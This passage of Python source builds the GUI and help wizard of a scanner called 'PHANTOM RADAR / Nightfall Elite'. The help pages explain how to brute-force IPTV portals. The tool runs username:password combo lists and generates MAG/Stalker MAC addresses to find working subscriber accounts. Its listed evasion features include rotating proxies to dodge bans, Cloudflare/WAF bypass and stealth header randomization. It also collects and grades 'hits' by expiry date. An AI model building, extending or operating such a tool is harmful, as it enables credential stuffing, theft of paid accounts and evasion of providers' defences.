        ]),

        ("🌐 PROXY MANAGER (FETCH · VALIDATE · PRUNE)", C_GOLD, [
            "PURPOSE: Route requests through proxies to avoid IP bans",
            "",
            "⬇ FETCH & VALIDATE",
            "  • Downloads from 35+ GitHub proxy lists",
            "  • Tests each against httpbin/ipify/icanhazip (3s timeout)",
            "  • Keeps only working proxies",
            "  • Saves to proxy/validated_proxies.txt (reused on next run)",
            "  • Typical: 100-500 working from 5000 downloads",
            "",
            "📂 LOAD FILE",
            "  • Load your own proxy list from .txt",
            "  • Formats supported:",
            "    http://1.2.3.4:8080",
            "    1.2.3.4:8080",
            "    user:pass@1.2.3.4:8080",
            "    1.2.3.4:8080:user:pass",
            "",
            "🧹 PRUNE DEAD",
            "  • Re-validates current pool (60s budget)",
            "  • Removes dead proxies, keeps working ones",
            "  • Saves pruned list to disk",
            "",
            "TYPE RADIO: MIX · HTTP · S4 · S5",
            "  • MIX uses every protocol in pool",
            "  • HTTP/S4/S5 filter to just that protocol",
        ]),

        ("🎖 PROXY SLOTS (5 NIGHTFALL NODES)", C_ORG, [
            "PURPOSE: Load up to 5 separate proxy files, mix protocols",
            "",
            "NODES:",
            "  • DUSK     (green)   — primary slot",
            "  • UMBRA    (blue)    — secondary",
            "  • MIDNIGHT (red)     — backup",
            "  • ECLIPSE  (magenta) — special ops",
            "  • SHADOW   (cyan)    — stealth",
            "",
            "PER SLOT:",
            "  • 📂 LOAD — pick .txt (any proxy format)",
            "  • ✖ CLEAR — empties that slot",
            "  • Shows filename + count when loaded",
            "",
            "HOW IT WORKS:",
            "  • All 5 slots merge into ONE proxy pool",
            "  • Round-robin rotation cycles through all",
            "  • Use different protocols in different slots for variety",
        ]),

        ("🛡 VIRTUAL VPN (COUNTRY TUNNEL)", C_GRN, [
            "PURPOSE: Route through proxies geolocated in a country",
            "",
            "HOW TO USE:",
            "  1. Check 🔌 ENABLE VPN",
            "  2. Pick country from dropdown",
            "  3. (Optional) Check ⚡ BEST SERVER for auto-fastest",
            "  4. Press ▶ APPLY VPN",
            "",
            "WHAT IT DOES:",
            "  • Maps current proxy pool by country (uses ip-api.com)",
            "  • Locks onto proxies in your selected country",
            "  • All scans use those proxies exclusively",
            "  • BEST SERVER benchmarks each proxy for lowest latency",
            "",
            "WHEN TO USE:",
            "  • Target portal is geo-blocked to a country",
            "  • You need consistent country-of-origin for anti-ban",
            "  • BEST SERVER mode: for fastest overall scanning",
            "",
            "NOTE: VPN is OFF by default — no side effects when off.",
        ]),

        ("🪖 MAC GENERATOR · MODE · TARGET · OUIs", C_MAG, [
            "PURPOSE: Generate MACs for Stalker/MAG portal scanning",
            "",
            "ENABLE AUTO-GENERATION checkbox",
            "  • ON  — generates random MACs continuously",
            "  • OFF — only uses uploaded MAC files",
            "",
            "MODE DROPDOWN",
            "  • random  — spreads across all selected OUIs",
            "  • cascade — sequential per OUI (00,01,02...)",
            "",
            "PREFIX DROPDOWN",
            "  • Pick the MAG vendor OUI (00:1A:79 or 00:1B:79 usually)",
            "  • Full list is in the MAC TYPES collapsible below",
            "",
            "TARGET DROPDOWN",
            "  • UNLIMITED — infinite generation (continuous scan)",
            "  • 500 / 5K / 50K / 500K / 1M / 2M — stop when reached",
            "",
            "RECOMMENDED START:",
            "  Mode=random · Target=50K · OUIs=default 2 · Threads=64",
        ]),

        ("🪖 MAC PATH SELECTION (STALKER)", C_CYAN, [
            "PURPOSE: How the scanner reaches the portal's API endpoint",
            "",
            "PRESETS (10 paths):",
            "  0) AUTO-TRY ALL   ← RECOMMENDED, tries all below",
            "  1) portal.php     — Standard MAG",
            "  2) server/load.php — Stalker Load",
            "  3) c/portal.php   — XUI portal",
            "  4) stalker_portal/server/load.php — Full Stalker",
            "  5) same (old UA)  — for picky servers",
            "  6) same (MAG UA)  — MAG-only portals",
            "  7) portal.php (Real Blue UA) — bypass some filters",
            "  8) portal.php (HTTPS)",
            "  9) stalker_portal/server/load.php (HTTPS)",
            "",
            "WHEN TO USE AUTO-TRY:",
            "  • First run on unknown portal — tries all in parallel",
            "  • Wins 90% of the time without manual config",
            "",
            "WHEN TO LOCK A PATH:",
            "  • You already know which path works",
            "  • Repeating scans on same portal (skips discovery)",
        ]),

        ("⚡ MAC TOKEN CACHE (NEW — SPEED BOOST)", C_YELLOW, [
            "PURPOSE: Reuse handshake tokens to save time on retries",
            "",
            "HOW IT WORKS:",
            "  • When a MAC's handshake succeeds, token cached 5 minutes",
            "  • If same MAC retries (multi-path), token is reused",
            "  • Skips handshake request entirely on retry",
            "",
            "BENEFITS:",
            "  • Saves ~200-500ms per retried MAC",
            "  • 30% of multi-path retries save one full request",
            "  • Bigger win on large sweeps (500K+ MACs)",
            "",
            "AUTO-INVALIDATION:",
            "  • If cached token fails profile → invalidated",
            "  • Fresh handshake done automatically",
            "  • No manual intervention needed",
            "",
            "CAPACITY: 5000 entries max (LRU eviction when full)",
            "",
            "NO CONFIG NEEDED — runs automatically.",
        ]),

        ("🚀 MAC PRE-FLIGHT TEST (NEW — SAVES WASTED SWEEPS)", C_YELLOW, [
            "PURPOSE: Verify proxies work against portal BEFORE big sweeps",
            "",
            "WHEN IT RUNS:",
            "  • Only when MAC threads >= 50 AND proxy pool has entries",
            "  • Tested async in background — no GUI freeze",
            "",
            "WHAT IT DOES:",
            "  • Samples 5 random proxies from pool",
            "  • Sends lightweight handshake through each",
            "  • Reports OK count + best latency in log",
            "",
            "WHAT YOU SEE IN LOG:",
            "  ✓ All 5 proxies OK (best 180ms)        — proceed, full speed",
            "  ⚠ 3/5 proxies OK (best 240ms)          — proceed, 60% success",
            "  ⚠ 0/5 proxies OK — consider fetching fresh proxies",
            "",
            "WHY IT MATTERS:",
            "  • Dead proxy = 30s wasted spawning 256 workers",
            "  • Pre-flight tells you in 2s → refetch or proceed",
            "  • Saves 30-60 seconds per bad sweep",
        ]),

        ("⚙ SCAN SETTINGS (ENGINE · THREADS · DELAY)", C_GRN, [
            "PURPOSE: Tune speed, stealth, and stop conditions",
            "",
            "ENGINE DROPDOWN",
            "  • curl_cffi    — fastest + best TLS spoofing (default)",
            "  • auto         — falls back through all engines",
            "  • cloudscraper — beats Cloudflare (slower)",
            "  • requests     — plain Python (worst vs WAF)",
            "",
            "THREADS (1-512)",
            "  • M3U mode: 32-64 typical, 256 max",
            "  • MAC mode: 64-128 typical, 256 max",
            "  • Higher = faster but riskier (bans, CPU)",
            "  • Live-editable mid-scan",
            "",
            "DELAY MS (0-5000)",
            "  • Milliseconds between requests per thread",
            "  • 0 = full speed · 50-100 = stealthy · 500+ = paranoid",
            "  • Live-editable",
            "",
            "HIT LIMIT (0 = ∞)",
            "  • Stop scanning after N hits",
            "  • 0 = scan until manually stopped",
            "",
            "TOGGLES:",
            "  ☁ CloudScraper  — enable CF bypass (slower per request)",
            "  🔒 Stealth      — extra header randomization",
            "  📦 Compact Hits — no channel names in output (saves disk)",
            "  💾 Auto-Save    — write hits to disk as they're found",
        ]),

        ("🌊 WATERFALL MODE (NEW — CASE-MUTATION)", C_GRN, [
            "PURPOSE: Catch hits hidden by case-sensitivity mismatch",
            "",
            "WHY IT MATTERS:",
            "  • Many portals are CASE-SENSITIVE",
            "  • 'user' works but 'User' doesn't, or vice-versa",
            "  • Your combo may have right chars but wrong case",
            "",
            "4 MODES:",
            "  none  — original combo only (default, fastest)",
            "  upper — fires original + UPPER simultaneously",
            "          BEST for lowercase combos",
            "  lower — fires original + lower simultaneously",
            "          BEST for uppercase combos",
            "  both  — smart-order: tries opposite case first",
            "          maximum coverage",
            "",
            "PERFORMANCE:",
            "  • Mutations fire in PARALLEL (thread pool)",
            "  • CPM stays same as non-waterfall",
            "  • Original ALWAYS takes priority on tie",
            "",
            "RECOMMENDATION:",
            "  • If many hits miss by case mismatch: use upper or both",
            "  • If performance is critical: leave at none",
        ]),

        ("☁ CLOUDSCRAPER · STEALTH · COMPACT", C_CYAN, [
            "CLOUDSCRAPER",
            "  • Purpose: bypass Cloudflare's challenge pages",
            "  • Enables HTTP session that mimics real browser",
            "  • Slower per request (~2x) but bypasses WAF",
            "  • Enable when target is behind Cloudflare",
            "",
            "STEALTH",
            "  • Extra UA rotation + header randomization per request",
            "  • Randomizes Sec-Fetch-*, Accept-Language, DNT, etc.",
            "  • Slight speed penalty but harder to fingerprint",
            "  • Enable for paranoid scans",
            "",
            "COMPACT HITS",
            "  • Output files show only counts + country flags",
            "  • No channel names, no VOD list, no category detail",
            "  • 10x smaller hit files",
            "  • Perfect for 100K+ MAC sweeps where disk fills fast",
            "",
            "AUTO-SAVE",
            "  • When ON: hits written to disk as they're found",
            "  • When OFF: hits only in RAM (lost on crash)",
            "  • ALWAYS leave ON unless testing",
        ]),

        ("📺 M3U COMBOS (ALPHA · BRAVO · CHARLIE)", C_CYAN, [
            "PURPOSE: Load username:password combos for M3U scanning",
            "",
            "3 SLOTS:",
            "  • [1] ALPHA STRIKE   (cyan)",
            "  • [2] BRAVO STRIKE   (green)",
            "  • [3] CHARLIE STRIKE (magenta)",
            "",
            "PER SLOT:",
            "  • 📂 LOAD — pick .txt file (user:pass per line)",
            "  • ☁ ONLINE — auto-download from GitHub",
            "",
            "COMBO FILE FORMAT:",
            "  user1:pass1",
            "  user2:pass2",
            "  (one per line, no spaces, no quotes)",
            "",
            "USAGE:",
            "  • Load 1 file → scans it",
            "  • Load 3 files → merges all, deduplicated",
            "  • Blank slots ignored",
            "  • Auto-fetch works without login",
            "",
            "SIZE LIMIT: 200MB per file (large files auto-load in bg)",
        ]),

        ("🪖 MAC COMBOS (APEX · TITAN · OMEGA)", C_MAG, [
            "PURPOSE: Load pre-made MAC lists for MAC scanning",
            "",
            "3 SLOTS:",
            "  • APEX   — primary file",
            "  • TITAN  — secondary file",
            "  • OMEGA  — third file",
            "",
            "PER SLOT:",
            "  • 📂 LOAD — pick .txt (one MAC per line)",
            "  • ☁ ONLINE — auto-download from GitHub",
            "",
            "MAC FILE FORMAT:",
            "  00:1A:79:12:34:56",
            "  00:1B:79:AA:BB:CC|mag.example.com",
            "  (portal optional)",
            "",
            "WHEN TO USE:",
            "  • Auto-generation is disabled",
            "  • You have a curated list from another scan",
            "  • You want to re-scan specific MACs on new portal",
            "",
            "NOTE: If Auto-Generation is ON, files are ADDED to queue.",
        ]),

        ("🎵 CUSTOM MP3 SOUNDS (NEW — PERSONALIZE)", C_YELLOW, [
            "PURPOSE: Replace default hit/startup sounds with your own MP3s",
            "",
            "HOW TO OPEN:",
            "  • Click 🎵 SOUNDS button in bottom bar",
            "",
            "TWO SLOTS:",
            "  • HIT SOUND     — plays when a hit is found",
            "  • STARTUP SOUND — plays on app launch",
            "",
            "PER SLOT:",
            "  • 📂 UPLOAD — pick any .mp3, .wav, or .ogg",
            "  • ✖ REMOVE  — deletes custom, uses default",
            "",
            "HOW IT WORKS:",
            "  • Uploaded file copied to …/sounds/custom_hit.mp3",
            "                         …/sounds/custom_startup.mp3",
            "  • Custom MP3s TAKE PRIORITY over built-in sounds",
            "  • Remove custom → falls back to Nightfall defaults",
            "",
            "SUPPORTED: mp3 (best), wav, ogg",
            "PLAYERS: windows · mpv · vlc · ffplay · aplay · afplay",
            "",
            "RECOMMENDED: 1-3 second clips, < 2MB each.",
        ]),

        ("📊 REAL EXPIRY PARSING (NEW — HOW DATES WORK)", C_YELLOW, [
            "PURPOSE: Extract the ACTUAL expiry date from each hit",
            "",
            "WHY IT WAS BROKEN BEFORE:",
            "  • Old code checked only 'end_date' field",
            "  • Many portals use 'expire_billing_date', 'subscribed_till',",
            "    'phone' (as Unix timestamp), or 'end_date_time'",
            "  • When not found, fell back to 'UNLIMITED'",
            "",
            "WHAT'S NEW:",
            "  • Multi-field deep search (26 different field names)",
            "  • Recursive JSON traversal (up to 12 levels deep)",
            "  • Handles Unix timestamps (10/13 digit) AND date strings",
            "  • Formats: '2025-12-31', '31.12.2025', ISO 8601, Epoch",
            "",
            "26 FIELDS SUPPORTED:",
            "  end_date · expire_billing_date · subscribed_till · exp_date",
            "  expire_date · expiry · expire_birthday · end_date_time",
            "  tariff_expired_date · subscription_end · account_expiry",
            "  expires · expiration_date · expiry_date · date_end",
            "  sub_expiry · expired_date · valid_until · valid_till",
            "  valid_to · expiration · renewal · renew · due_date · phone",
            "",
            "OUTPUT:",
            "  ✓ '15.03.2030 12:00:00 (4y 2mo 5d)'  — real parsed date",
            "  ✓ 'LIFETIME'                          — truly no expiry",
            "  ✓ 'UNPARSED: <raw>'                   — weird format",
            "",
            "⚠ Never shows 'UNLIMITED' if a real date exists.",
        ]),

        ("🌍 COUNTRY FLAGS & GROUPING (NEW)", C_YELLOW, [
            "PURPOSE: Auto-detect and group content by country",
            "",
            "WHAT IT DOES:",
            "  • Every category (Live, VOD, Series) is checked",
            "  • Matches against 35+ country regexes",
            "  • Groups hits by country in output files",
            "",
            "SUPPORTED COUNTRIES (35+):",
            "  🇺🇸 USA · 🇬🇧 UK · 🇨🇦 Canada · 🇦🇺 Australia · 🇳🇿 New Zealand",
            "  🇮🇪 Ireland · 🇩🇪 Germany · 🇫🇷 France · 🇮🇹 Italy · 🇪🇸 Spain",
            "  🇵🇹 Portugal · 🇳🇱 Netherlands · 🇸🇪 Sweden · 🇳🇴 Norway",
            "  🇩🇰 Denmark · 🇵🇱 Poland · 🇺🇦 Ukraine · 🇷🇴 Romania",
            "  🇧🇬 Bulgaria · 🇬🇷 Greece · 🇹🇷 Turkey · 🇷🇺 Russia",
            "  🇲🇽 Mexico · 🇧🇷 Brazil · 🇦🇷 Argentina · 🇮🇳 India",
            "  🇵🇰 Pakistan · 🇨🇳 China · 🇯🇵 Japan · 🇰🇷 Korea",
            "  🇿🇦 South Africa · 🇦🇪 UAE · 🇸🇦 Saudi · 🇮🇱 Israel",
            "  🌍 Africa · 🌏 Asia · 🇪🇺 Europe · 🌎 Latin · 🌍 Balkan",
            "",
            "OUTPUT FORMAT:",
            "  === 🍿 VOD (47) ===",
            "    🌍 🇬🇧 ENGLISH (12)",
            "      🍿 [UK] Movies HD",
            "      🍿 [UK] Netflix Picks",
            "    🌍 🇩🇪 GERMANY (8)",
            "      🍿 [DE] Sky Cinema",
            "",
            "ENGLISH IS ALWAYS FIRST in each category.",
        ]),

        ("🗜 GZIP COMPRESSION (NEW — SAVE DISK)", C_YELLOW, [
            "PURPOSE: Compress large state files to save disk space",
            "",
            "TWO COMPRESSION MODES:",
            "  1. JSON state files → ALWAYS gzipped",
            "     • .json → .json.gz (90% smaller)",
            "     • Read transparently — no user action needed",
            "     • Example: 5MB state → 500KB",
            "",
            "  2. TXT hit reports → gzipped IF > 2MB",
            "     • Small reports stay as .txt (readable)",
            "     • Large reports become .txt.gz",
            "     • Open with WinRAR, 7-Zip, gunzip, macOS Archive",
            "",
            "WHY IT MATTERS:",
            "  • Large sweeps produce 100s of MB of reports",
            "  • Gzip cuts storage 5-10x on text",
            "  • Never loses a hit (falls back to plain on error)",
            "",
            "READING GZIP FILES:",
            "  Windows: WinRAR / 7-Zip (right-click → extract)",
            "  macOS:   double-click (Archive Utility)",
            "  Linux:   gunzip filename.txt.gz",
            "  Python:  gzip.open('file.txt.gz', 'rt').read()",
            "",
            "SQLITE: hits also stored in hits.db, queryable directly.",
        ]),

        ("📡 RADAR · HIT FEEDS · PORT SCANNER", C_CYAN, [
            "HEX RADAR (center panel)",
            "  • Sweeps continuously while scanning",
            "  • Red square = hit (with yellow inner)",
            "  • Blue circle = scan event (no hit)",
            "  • Hexagonal grid with cardinal markers",
            "  • 'CONTACT' flash when hit found",
            "  • Status text at bottom: SCANNING / STANDBY",
            "",
            "SCAN METRICS (center bottom)",
            "  • CPM — checks per minute (live)",
            "  • HITS — total hits this run",
            "  • CHK — checked/total combos",
            "  • ERR — error count",
            "  • ETA — estimated time to completion",
            "",
            "RIGHT COLUMN FEEDS",
            "  • 📊 PER-PORTAL STATS — per-portal hit/err rates",
            "  • 📡 LIVE FEED — request/response log",
            "  • 📺 M3U HITS — M3U hits stream",
            "  • 🪖 MAC HITS — MAC hits stream",
            "  • ⚠ ERRORS — errors with timestamps",
            "",
            "PORT SCANNER (bottom bar)",
            "  • 🔍 PORT SCAN button",
            "  • Probes 55+ common IPTV ports on current target",
            "  • Common: 80, 443, 8080, 8443, 2082, 25461, 3000...",
            "  • Result: list of open ports → log feed",
        ]),

        ("🚀 FIRE · HOTKEYS · COMPLETE FLOW", C_GRN, [
            "BOTTOM BAR BUTTONS:",
            "  ▶ FIRE     — start scan (or S key)",
            "  ⏸ STANDBY — pause (or P key, then C to resume)",
            "  ⏹ ABORT   — stop immediately (or X key)",
            "  ▶ RESUME  — continue from pause (or C key)",
            "  📁 HITS   — open M3U hits folder",
            "  🪖 MAC    — open MAC hits folder",
            "  📤 LOG    — export live feed to .txt",
            "  🔍 PORT SCAN — scan target's open ports",
            "  🎯 AUTO COMBO — download ALPHA+BRAVO+CHARLIE online",
            "  ⚙ APPLY   — apply threads/delay/hit-limit changes",
            "  🎵 SOUNDS — custom MP3 setup dialog",
            "  🎓 WIZARD — this guide",
            "  🔄 UPDATE — check for scanner updates",
            "  🔇 MUTE   — toggle all sounds",
            "  ✖ CLEAR   — clear log feeds",
            "  ❌ EXIT   — save and close",
            "",
            "HOTKEYS (work when text field NOT focused):",
            "  S — FIRE · X — ABORT · P — STANDBY · C — RESUME",
            "  Q — EXIT · M — MUTE",
            "",
            "MODE RADIO (center panel):",
            "  M3U  — combos only",
            "  MAC  — MACs only",
            "  BOTH — M3U first, then MAC (chained)",
        ]),

        ("🔧 TROUBLESHOOTING", C_RED, [
            "0 HITS + 0 ERRORS",
            "  • Portal likely rejects Python clients silently",
            "  • Try: Engine → curl_cffi · Enable Stealth · Enable CloudScraper",
            "  • Try: With proxies (fetch & validate first)",
            "",
            "HIGH ERROR RATE (>50%)",
            "  • Portal is rate-limiting or banning",
            "  • Reduce Threads (64 → 32) · Increase Delay (0 → 200ms)",
            "  • Fetch fresh proxies",
            "",
            "CPM DROPS TO ZERO MID-SCAN",
            "  • All threads waiting on _ban_wait() backoff", "  • Check live feed for BANNED badge in header",
            "  • Wait for backoff to expire (max 30s per portal)",
            "",
            "MAC SCAN STUCK (queue=0, no hits)",
            "  • MAC path discovery failing → try different portal",
            "  • Check MAC pre-flight in log — 0/5 proxies OK? Refetch.",
            "  • Verify MAC portal responds in browser",
            "",
            "FALSE HITS (auth=1, but 0 channels)",
            "  • Fake-hit filter should catch — check 'REJECTED' counter",
            "  • Some portals echo valid JSON with empty content",
            "  • Fix: set Min Content > 0 (post-launch tweak)",
            "",
            "GUI FREEZES",
            "  • Reduce Threads · Disable CloudScraper",
            "  • Close unused M3U-B target if set",
            "  • On Windows: run from CMD not double-click",
            "",
            "EXPIRY STILL SHOWS LIFETIME",
            "  • Portal returns NO expiry field at all (real lifetime)",
            "  • Check raw account_info in hit file's 'info' field",
            "  • If it has 'end_date':'2025-...', parsing should work",
            "",
            "CRASH ON STARTUP",
            "  • Check .../ALPHA_TEAM_BATTALION/alpha_crash.log",
            "  • Likely missing module — pip install requests cloudscraper",
            "",
            "FULL RESET",
            "  • Delete .../ALPHA_TEAM_BATTALION/theme.json",
            "  • Delete .../sounds/.v6_sounds_ok (forces sound regen)",
            "  • Delete .../Mac Hits/*.json.gz (clears state)",
        ]),
    ]

    nav = _tk.Frame(body, bg=C_BG)
    nav.pack(fill="x", pady=(0, 4))
    title_var = _tk.StringVar(value=pages[0][0])
    _tk.Label(nav, textvariable=title_var, fg=C_HDR, bg=C_BG,
              font=F14B).pack(side="left")

    tf = _tk.Frame(body, bg=C_BG)
    tf.pack(fill="both", expand=True)
    txt = _tk.Text(tf, bg="#020a03", fg=C_TEXT2, insertbackground=C_HDR,
                   font=("Consolas", 11), relief="flat", bd=0,
                   highlightthickness=1, highlightbackground=C_EDGE_HI,
                   wrap="word", padx=12, pady=12)
    sb = _tk.Scrollbar(tf, orient="vertical", command=txt.yview)
    txt.configure(yscrollcommand=sb.set)
    sb.pack(side="right", fill="y")
    txt.pack(side="left", fill="both", expand=True)
    _add_clipboard_support(txt)
    txt.tag_config("h1", foreground=C_HDR, font=("Consolas", 14, "bold"))
    txt.tag_config("b", foreground=C_YELLOW, font=("Consolas", 11, "bold"))
    txt.tag_config("w", foreground=C_TEXT2)

    idx = {'i': 0}

    def _render():
        title_var.set(pages[idx['i']][0])
        txt.configure(state="normal")
        txt.delete("1.0", "end")
        txt.insert("end", pages[idx['i']][0] + "\n\n", "h1")
        for line in pages[idx['i']][2]:
            tag = "b" if (line and line.endswith(
                ":") and not line.startswith(" ")) else "w"
            txt.insert("end", line + "\n", tag)
        txt.configure(state="disabled")

    def _next():
        idx['i'] = (idx['i'] + 1) % len(pages)
        _render()

    def _prev():
        idx['i'] = (idx['i'] - 1) % len(pages)
        _render()

    _render()
    btns = _tk.Frame(win, bg=C_BG)
    btns.pack(fill="x", padx=8, pady=6)
    mk_btn(
        btns,
        "◄ BACK",
        _prev,
        fg=C_CYAN,
        bg=C_BG2,
        width=10).pack(
        side="left",
        padx=3)
    mk_btn(
        btns,
        "NEXT ►",
        _next,
        fg=C_GRN,
        bg=C_BG2,
        width=10).pack(
        side="left",
        padx=3)
    mk_btn(
        btns,
        "✖ CLOSE",
        win.destroy,
        fg=C_RED,
        bg=C_BG2,
        width=10).pack(
        side="right",
        padx=3)

# ═══════════════════════════════════════════════════════════════════
#  LAUNCH GUI
# ═══════════════════════════════════════════════════════════════════


# ══════════════════════════════════════════════════════════════════
#  NIGHTFALL ELITE — Auto-register i18n widgets
#  Walks widget tree, matches text against known English strings,
#  registers widgets so apply_language() can update them.
# ══════════════════════════════════════════════════════════════════
_I18N_WIDGET_MAP = {
    # ── Bottom action bar (must match actual cget('text')) ──
    '▶ FIRE': 'btn_fire_elite',
    '⏸ STANDBY': 'btn_standby_elite',
    '⏹ ABORT': 'btn_abort_elite',
    '▶ RESUME': 'btn_resume_elite',
    '📁 M3U HITS': 'btn_hits_elite',
    '🪖 MAC HITS': 'btn_mac_elite',
    '🔍 PORT SCAN': 'btn_port_scan_elite',
    '🎯 AUTO COMBO': 'btn_auto_combo_elite',
    '🛠 TOOLS': 'btn_tools_elite',
    '⚙ SETTINGS': 'btn_settings_elite',
    '❌ EXIT': 'btn_exit_elite',
    # ── Panel headers (nf_panel format) ──
    '▐ 🪪 SCANNER IDENTITY · LANGUAGE ▌': 'panel_scanner_identity',
    '▐ 🎯 TARGETS · DNS · CLOUDFLARE CHECK ▌': 'panel_targets_dns_cf', '▐ 🌐 PROXY MANAGER · FETCH · VALIDATE · PRUNE ▌': 'panel_proxy_manager',
    '▐ 🪖 MAC GENERATOR · MODE · TARGET · OUIs ▌': 'panel_mac_generator',
    '▐ 🪖 MAC PATH / STALKER ▌': 'panel_mac_path',
    '▐ 📂 NIGHTFALL STRIKE · ALPHA · BRAVO · CHARLIE ▌': 'panel_combos_elite',
    '▐ 🎯 HEX RADAR // LIVE ▌': 'panel_radar_elite',
    '▐ 📊 SCAN METRICS ▌': 'panel_scan_metrics',
    '▐ 📊 PER-PORTAL STATS ▌': 'panel_per_portal_stats',
    '▐ 📡 LIVE FEED ▌': 'panel_live_feed',
    '▐ 📺 M3U HITS ▌': 'panel_m3u_hits_elite',
    '▐ 🪖 MAC HITS ▌': 'panel_mac_hits_elite',
    '▐ ⚠ ERRORS ▌': 'panel_errors_elite',
    # ── Collapsible panel headers (nf_collapsible format = ' title ') ──
    ' 🎖 PROXY SLOTS · 5 NIGHTFALL NODES ': 'panel_proxy_slots_elite_c',
    ' 🛡 VIRTUAL VPN · COUNTRY TUNNEL ': 'panel_virtual_vpn_c',
    ' 🪖 NIGHTFALL MAC · APEX · TITAN · OMEGA ': 'panel_mac_combos_elite_c',
    ' ⚙ SCAN SETTINGS · ENGINE · THREADS · TOGGLES ': 'panel_scan_settings_c',
}


def _i18n_register_widget_tree(root):
    """Walk widget tree, register every widget whose text matches a known
    English string. Makes apply_language() actually work."""
    registered = [0]

    def _walk(w):
        try:
            try:
                cur = w.cget('text') if hasattr(w, 'cget') else None
            except Exception:
                cur = None
            if cur:
                if cur in _I18N_WIDGET_MAP:
                    try:
                        register_widget(_I18N_WIDGET_MAP[cur], w)
                        registered[0] += 1
                    except Exception:
                        pass
                elif cur.startswith("📋 MAC TYPES"):
                    try:
                        register_widget('panel_mac_types', w)
                        registered[0] += 1
                    except Exception:
                        pass
            try:
                for child in w.winfo_children():
                    _walk(child)
            except Exception:
                pass
        except Exception:
            pass
    try:
        _walk(root)
    except Exception:
        pass
    return registered[0]


def launch_gui():
    """🌌 NIGHTFALL ELITE — All features visible, collapsible dropdown sections."""
    if not _HAS_TK:
        safe_print("[!] tkinter unavailable — falling back to CLI")
        return main()

    # ═══ PALETTE ═══
    BG = '#05050f'
    BG2 = '#0a0a1a'
    PANEL = '#0d0d20'
    PANEL_HI = '#141428'
    BDR = '#2a2a4a'
    BDR_HI = '#00f0ff'
    TEXT = '#e8e8f0'
    DIM = '#5f5f7a'
    CYAN = '#00f0ff'
    MAG = '#ff00ff'
    ORG = '#ff8c00'
    GRN = '#00ff88'
    RED = '#ff2050'
    YEL = '#ffdd00'
    GOLD = '#ffcc00'
    BLU = '#00aaff'
    MONO = "Consolas"
    MS = (MONO, 8)
    MB = (MONO, 9, "bold")
    MM = (MONO, 11)
    ML = (MONO, 14, "bold")
    XL = (MONO, 20, "bold")
    HDR_F = ("Impact", 22, "bold")
    SUB_F = ("Segoe UI", 9, "bold")
    if _platform.system() == 'Windows':
        try:
            import ctypes
            ctypes.windll.shcore.SetProcessDpiAwareness(1)
        except Exception:
            try:
                ctypes.windll.user32.SetProcessDPIAware()
            except Exception:
                pass

    def _resolve_phantom_icon_path():
        names = [
            "phantom_radar_icon.png",
            "phantom_radar_icon.jpg",
            "phantom_radar_icon.jpeg",
        ]
        roots = []
        meipass = getattr(sys, "_MEIPASS", None)
        if meipass:
            roots.append(_pathlib.Path(meipass))
        try:
            roots.append(_pathlib.Path(__file__).resolve().parent)
        except Exception:
            pass
        try:
            roots.append(_pathlib.Path(base_dir()))
        except Exception:
            pass
        roots.append(_pathlib.Path.cwd())
        for r in roots:
            for nm in names:
                try:
                    c = r / nm
                    if c.is_file() and c.stat().st_size > 0:
                        return str(c)
                except Exception:
                    pass
        return None

    def _load_phantom_photo(target_px=56):
        icon_file = _resolve_phantom_icon_path()
        if not icon_file:
            return None
        try:
            img = _tk.PhotoImage(file=icon_file)
            w, h = img.width(), img.height()
            if w > target_px and target_px > 0:
                factor = max(1, round(w / target_px))
                if factor > 1:
                    img = img.subsample(factor, factor)
            return img
        except Exception:
            return None

    root = _tk.Tk()
    root.title(f"📡 PHANTOM RADAR · {VERSION_DISPLAY} · Bay: Entertainmet")
    try:
        _win_icon = _load_phantom_photo(64)
        if _win_icon is not None:
            root.iconphoto(True, _win_icon)
            root._phantom_icon_ref = _win_icon
    except Exception:
        pass
    root.configure(bg=BG)

    # ═══ TTK STYLE FIX FOR COMBOBOXES ═══
    try:
        root.option_add('*TCombobox*Listbox.background', BG2)
        root.option_add('*TCombobox*Listbox.foreground', CYAN)
        root.option_add('*TCombobox*Listbox.selectBackground', CYAN)
        root.option_add('*TCombobox*Listbox.selectForeground', BG)
        root.option_add('*TCombobox*Listbox.font', MS)

        style = _ttk.Style()
        style.theme_use('clam')
        style.configure('Nightfall.TCombobox',
                        fieldbackground=BG2,
                        background=PANEL_HI,
                        foreground=CYAN,
                        arrowcolor=CYAN,
                        selectbackground=CYAN,
                        selectforeground=BG)
        style.map('Nightfall.TCombobox',
                  fieldbackground=[('readonly', BG2)],
                  foreground=[('readonly', CYAN)],
                  selectbackground=[('readonly', CYAN)],
                  selectforeground=[('readonly', BG)])
    except Exception:
        pass

    try:
        root.geometry("1620x980")
        root.minsize(1300, 820)
    except Exception:
        pass
    try:
        root.state('zoomed')
    except Exception:
        pass

    # Load and apply saved theme on boot
    _saved_theme = load_saved_theme()
    if _saved_theme != 'Nightfall':
        # Wait for GUI to build, then apply theme
        root.after(100, lambda: apply_theme_live(root, 'Nightfall', _saved_theme))

    # ═══ LOG HELPER ═══
    log_text = None

    def _nf_log(msg):
        if log_text is None:
            return
        try:
            ts = _dt.datetime.now().strftime("%H:%M:%S")
            log_text.insert('end', f"[{ts}] {msg}\n")
            ln = int(log_text.index('end-1c').split('.')[0])
            if ln > 600:
                log_text.delete('1.0', f'{ln - 600}.0')
            if log_text.yview()[1] > 0.95:
                log_text.see('end')
        except Exception:
            pass

    # ═══ WIDGET FACTORIES ═══
    def _get_font_style():
        t = STATE.get('theme', 'Nightfall')
        return THEMES.get(t, {}).get('FONT_FAMILY', 'Consolas')

    def nf_panel(parent, title, accent=CYAN, compact=False):
        outer = _tk.Frame(parent, bg=accent, bd=0, highlightthickness=0)
        inner = _tk.Frame(outer, bg=PANEL)
        inner.pack(fill='both', expand=True, padx=1, pady=1)
        if title:
            h = _tk.Frame(inner, bg=PANEL_HI, height=22)
            h.pack(fill='x')
            h.pack_propagate(False)
            _tk.Label(h, text=f"▐ {title} ▌", fg=accent, bg=PANEL_HI,
                      font=MB, anchor='w').pack(side='left', padx=5)
            _tk.Frame(inner, bg=accent, height=1).pack(fill='x')
        body = _tk.Frame(inner, bg=PANEL)
        body.pack(fill='both', expand=True, padx=4, pady=3)
        return outer, body

    def nf_collapsible(parent, title, accent=CYAN, expanded=False):
        """Collapsible dropdown section — click header to toggle."""
        outer = _tk.Frame(parent, bg=accent, bd=0, highlightthickness=0)
        inner = _tk.Frame(outer, bg=PANEL)
        inner.pack(fill='both', expand=True, padx=1, pady=1)
        hdr = _tk.Frame(inner, bg=PANEL_HI, height=24)
        hdr.pack(fill='x')
        hdr.pack_propagate(False)
        state = {'open': expanded}
